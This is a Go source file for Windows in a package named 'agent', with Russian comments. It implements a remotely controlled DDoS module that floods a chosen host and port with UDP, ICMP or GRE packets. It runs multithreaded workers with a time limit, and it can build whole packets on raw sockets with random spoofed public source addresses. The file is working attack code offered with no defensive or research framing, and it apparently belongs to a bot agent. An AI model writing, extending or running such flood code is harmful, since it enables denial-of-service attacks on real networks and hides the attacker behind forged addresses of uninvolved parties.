//go:build windows

package agent

// M6: L3-флуд (UDP/ICMP/GRE) с опциональным спуфом источника.
// Сырые IP-сокеты строят пакет целиком; без спуфа — обычный UDPConn (быстрее).

import (
	"context"
	"encoding/binary"
	"errors"
	"fmt"
	"log"
	"math/rand/v2"
	"net"
	"strings"
	"sync"
	"sync/atomic"
	"time"
)

type floodConf struct {
	IP       net.IP
	Port     int
	Mode     string // udp | icmp | gre
	Threads  int
	Duration time.Duration
	Spoof    bool
}

type floodRun struct {
	cfg    floodConf
	cancel context.CancelFunc
	sent   atomic.Uint64
	bytes  atomic.Uint64
	start  time.Time
	mu     sync.Mutex
	conn   net.PacketConn // для спуфа/ICMP/GRE
}

var (
	floodMu  sync.Mutex
	flooding *floodRun
	floodWG  sync.WaitGroup
)

// parseFlood — «host port [udp|icmp|gre] [сек] [spoof] [потоков]».
func parseFlood(arg string) (floodConf, error) {
	f := strings.Fields(arg)
	if len(f) < 1 {
		return floodConf{}, errors.New("нужен адрес цели")
	}
	cfg := floodConf{Mode: "udp", Threads: 4, Duration: 300 * time.Second}
	ip, err := net.ResolveIPAddr("ip4", f[0])
	if err != nil || ip == nil {
		return cfg, fmt.Errorf("адрес: %w", err)
	}
	cfg.IP = ip.IP
	if len(f) > 1 {
		if _, err := fmt.Sscanf(f[1], "%d", &cfg.Port); err != nil || cfg.Port <= 0 || cfg.Port > 65535 {
			return cfg, errors.New("порт: 1..65535")
		}
	} else {
		cfg.Port = 80
	}
	if len(f) > 2 {
		switch m := strings.ToLower(f[2]); m {
		case "udp", "icmp", "gre":
			cfg.Mode = m
		default:
			return cfg, errors.New("режим: udp|icmp|gre")
		}
	}
	if len(f) > 3 {
		var sec int
		if _, err := fmt.Sscanf(f[3], "%d", &sec); err == nil && sec >= 10 {
			cfg.Duration = time.Duration(min(sec, 3600)) * time.Second
		}
	}
	for _, v := range f[4:] {
		switch strings.ToLower(v) {
		case "spoof":
			cfg.Spoof = true
		default:
			var n int
			if _, err := fmt.Sscanf(v, "%d", &n); err == nil && n >= 1 && n <= 64 {
				cfg.Threads = n
			}
		}
	}
	if cfg.Mode == "icmp" {
		cfg.Spoof = true // ICMP без спуфа смысла мало
	}
	return cfg, nil
}

func (f *floodRun) status() map[string]any {
	el := time.Since(f.start).Seconds()
	if el < 0.5 {
		el = 0.5
	}
	sent, bytes := f.sent.Load(), f.bytes.Load()
	return map[string]any{
		"target": fmt.Sprintf("%s:%d", f.cfg.IP, f.cfg.Port),
		"mode":   f.cfg.Mode, "spoof": f.cfg.Spoof,
		"pps": sent / uint64(el), "mbps": float64(bytes*8) / el / 1e6,
		"sent": sent, "elapsed": int(el), "threads": f.cfg.Threads,
	}
}

// floodStart — запуск; watchdog по длительности.
func floodStart(arg string) (map[string]any, error) {
	cfg, err := parseFlood(arg)
	if err != nil {
		return nil, err
	}
	floodMu.Lock()
	if flooding != nil {
		floodMu.Unlock()
		return flooding.status(), errors.New("флуд уже идёт")
	}
	ctx, cancel := context.WithTimeout(context.Background(), cfg.Duration)
	run := &floodRun{cfg: cfg, cancel: cancel, start: time.Now()}
	if cfg.Spoof {
		proto := "ip4:" + cfg.Mode
		pc, err := net.ListenPacket(proto, "0.0.0.0")
		if err != nil {
			cancel()
			floodMu.Unlock()
			return nil, fmt.Errorf("сырой сокет: %w (нужен админ)", err)
		}
		run.conn = pc
	} else if cfg.Mode == "udp" {
		// без спуфа — обычный UDP на каждый поток свой
	}
	flooding = run
	floodMu.Unlock()

	for i := 0; i < cfg.Threads; i++ {
		floodWG.Add(1)
		go func(id int) {
			defer floodWG.Done()
			if run.conn != nil {
				run.rawWorker(ctx, id)
			} else {
				run.udpWorker(ctx, id)
			}
		}(i)
	}
	go func() {
		floodWG.Wait()
		if run.conn != nil {
			_ = run.conn.Close()
		}
		floodMu.Lock()
		if flooding == run {
			flooding = nil
		}
		floodMu.Unlock()
		cancel()
		log.Printf("flood: стоп %s за %s", cfg.IP, time.Since(run.start).Round(time.Second))
	}()
	log.Printf("flood: %s %s:%d потоков %d спуф=%v", cfg.Mode, cfg.IP, cfg.Port, cfg.Threads, cfg.Spoof)
	return run.status(), nil
}

func floodStop() map[string]any {
	floodMu.Lock()
	defer floodMu.Unlock()
	if flooding == nil {
		return map[string]any{"running": false}
	}
	flooding.cancel()
	return flooding.status()
}

func floodStatus() map[string]any {
	floodMu.Lock()
	defer floodMu.Unlock()
	if flooding == nil {
		return map[string]any{"running": false}
	}
	st := flooding.status()
	st["running"] = true
	return st
}

// udpWorker — быстрый путь без спуфа.
func (f *floodRun) udpWorker(ctx context.Context, id int) {
	local := &net.UDPAddr{Port: 40000 + rand.IntN(20000)}
	conn, err := net.DialUDP("udp", local, &net.UDPAddr{IP: f.cfg.IP, Port: f.cfg.Port})
	if err != nil {
		return
	}
	defer conn.Close()
	buf := make([]byte, 1400)
	for {
		select {
		case <-ctx.Done():
			return
		default:
		}
		n := 64 + rand.IntN(len(buf)-64)
		if _, err := conn.Write(buf[:n]); err != nil {
			continue
		}
		f.sent.Add(1)
		f.bytes.Add(uint64(n))
	}
}

// rawWorker — полный IP-пакет в сырой сокет (спуф).
func (f *floodRun) rawWorker(ctx context.Context, id int) {
	buf := make([]byte, 1500)
	for {
		select {
		case <-ctx.Done():
			return
		default:
		}
		n := 80 + rand.IntN(len(buf)-80)
		pkt := buf[:n]
		src := randomSrcIP()
		var err error
		switch f.cfg.Mode {
		case "udp":
			err = buildUDP(pkt, src, f.cfg.IP, f.cfg.Port, id)
		case "icmp":
			err = buildICMP(pkt, src, f.cfg.IP, id)
		case "gre":
			err = buildGRE(pkt, src, f.cfg.IP, f.cfg.Port, id)
		}
		if err != nil {
			continue
		}
		if _, err := f.conn.WriteTo(pkt, nil); err != nil {
			continue
		}
		f.sent.Add(1)
		f.bytes.Add(uint64(n))
	}
}

// randomSrcIP — правдоподобный публичный адрес.
func randomSrcIP() net.IP {
	for {
		b := [4]byte{byte(rand.IntN(223) + 1), byte(rand.IntN(256)), byte(rand.IntN(256)), byte(rand.IntN(254) + 1)}
		switch {
		case b[0] == 10, b[0] == 127, b[0] >= 224:
			continue
		case b[0] == 172 && b[1] >= 16 && b[1] <= 31:
			continue
		case b[0] == 192 && b[1] == 168:
			continue
		}
		return net.IP(b[:])
	}
}

// ---------- сборка пакетов ----------

// buildIP — 20-байтный заголовок; возвращает смещение payload.
func buildIP(pkt []byte, src, dst net.IP, proto uint8) int {
	pkt[0] = 0x45
	pkt[1] = 0
	binary.BigEndian.PutUint16(pkt[2:], uint16(len(pkt)))
	binary.BigEndian.PutUint16(pkt[4:], uint16(rand.IntN(65536)))
	binary.BigEndian.PutUint16(pkt[6:], 0x4000) // DF
	pkt[8] = 64                                 // TTL
	pkt[9] = proto
	copy(pkt[12:16], src.To4())
	copy(pkt[16:20], dst.To4())
	binary.BigEndian.PutUint16(pkt[10:], csum(pkt[:20]))
	return 20
}

func buildUDP(pkt []byte, src, dst net.IP, port int, id int) error {
	if len(pkt) < 28 {
		return errors.New("мало")
	}
	off := buildIP(pkt, src, dst, 17)
	udp := pkt[off:]
	binary.BigEndian.PutUint16(udp[0:], uint16(40000+rand.IntN(20000)))
	binary.BigEndian.PutUint16(udp[2:], uint16(port))
	binary.BigEndian.PutUint16(udp[4:], uint16(len(udp)))
	fillPayload(udp[8:], id)
	binary.BigEndian.PutUint16(udp[6:], udpCsum(udp, src, dst))
	return nil
}

func buildICMP(pkt []byte, src, dst net.IP, id int) error {
	if len(pkt) < 28 {
		return errors.New("мало")
	}
	off := buildIP(pkt, src, dst, 1)
	ic := pkt[off:]
	ic[0] = 8 // echo
	ic[1] = 0
	binary.BigEndian.PutUint16(ic[4:], uint16(id&0xffff))
	binary.BigEndian.PutUint16(ic[6:], 1)
	fillPayload(ic[8:], id)
	binary.BigEndian.PutUint16(ic[2:], csum(ic))
	return nil
}

func buildGRE(pkt []byte, src, dst net.IP, port int, id int) error {
	if len(pkt) < 58 {
		return errors.New("мало")
	}
	off := buildIP(pkt, src, dst, 47)
	gre := pkt[off:]
	gre[0] = 0
	gre[1] = 0
	binary.BigEndian.PutUint16(gre[2:], 0x0800) // юнит: внутри IPv4
	inner := gre[4:]
	innerOff := buildIP(inner, src, dst, 17)
	udp := inner[innerOff:]
	binary.BigEndian.PutUint16(udp[0:], uint16(40000+rand.IntN(20000)))
	binary.BigEndian.PutUint16(udp[2:], uint16(port))
	binary.BigEndian.PutUint16(udp[4:], uint16(len(udp)))
	fillPayload(udp[8:], id)
	binary.BigEndian.PutUint16(udp[6:], udpCsum(udp, src, dst))
	return nil
}

func fillPayload(b []byte, id int) {
	// быстрый псевдослучайный поток, не rand-вызовы на каждый байт
	x := uint32(id)*0x9E3779B1 + 0x85EBCA6B
	for i := range b {
		x ^= x << 13
		x ^= x >> 17
		x ^= x << 5
		b[i] = byte(x)
	}
}

// csum — контрольная сумма с одним's complement.
func csum(b []byte) uint16 {
	var s uint32
	for i := 0; i+1 < len(b); i += 2 {
		s += uint32(b[i])<<8 | uint32(b[i+1])
	}
	if len(b)%2 == 1 {
		s += uint32(b[len(b)-1]) << 8
	}
	for s>>16 != 0 {
		s = s&0xffff + s>>16
	}
	return ^uint16(s)
}

// udpCsum — с псевдозаголовком.
func udpCsum(udp []byte, src, dst net.IP) uint16 {
	ph := make([]byte, 12)
	copy(ph[0:4], src.To4())
	copy(ph[4:8], dst.To4())
	ph[8] = 0
	ph[9] = 17
	binary.BigEndian.PutUint16(ph[10:], uint16(len(udp)))
	var s uint32
	for _, part := range [][]byte{ph, udp} {
		for i := 0; i+1 < len(part); i += 2 {
			s += uint32(part[i])<<8 | uint32(part[i+1])
		}
		if len(part)%2 == 1 {
			s += uint32(part[len(part)-1]) << 8
		}
	}
	for s>>16 != 0 {
		s = s&0xffff + s>>16
	}
	c := ^uint16(s)
	if c == 0 {
		return 0xffff
	}
	return c
}
